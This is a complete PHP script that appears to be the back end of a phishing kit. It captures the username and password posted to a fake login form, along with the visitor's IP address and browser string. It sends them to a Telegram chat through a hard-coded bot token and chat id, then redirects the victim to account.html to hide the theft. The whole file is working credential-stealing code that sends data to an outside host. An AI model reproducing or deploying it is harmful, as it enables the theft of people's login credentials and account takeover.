<?php
$zabi = getenv("REMOTE_ADDR");
$message .= "--++-----[NO]-----++--\n";
$message .= "Log : ".$_POST['username']."\n";
$message .= "Pass : ".$_POST['password']."\n";
$message .= "-------------- IP Infos ------------\n";
$message .= "IP       : $zabi\n";
$message .= "BROWSER  : ".$_SERVER['HTTP_USER_AGENT']."\n";
$message .= "--------------------------------------------\n";
$token = "8364044378:AAFJhK5QfcB7--EpxW5Jafmzhx0oLd5G01A";
$data = [
    'text' => $message,
    'chat_id' => '-4873956773'
];
file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query($data) );


header("Location: account.html");?>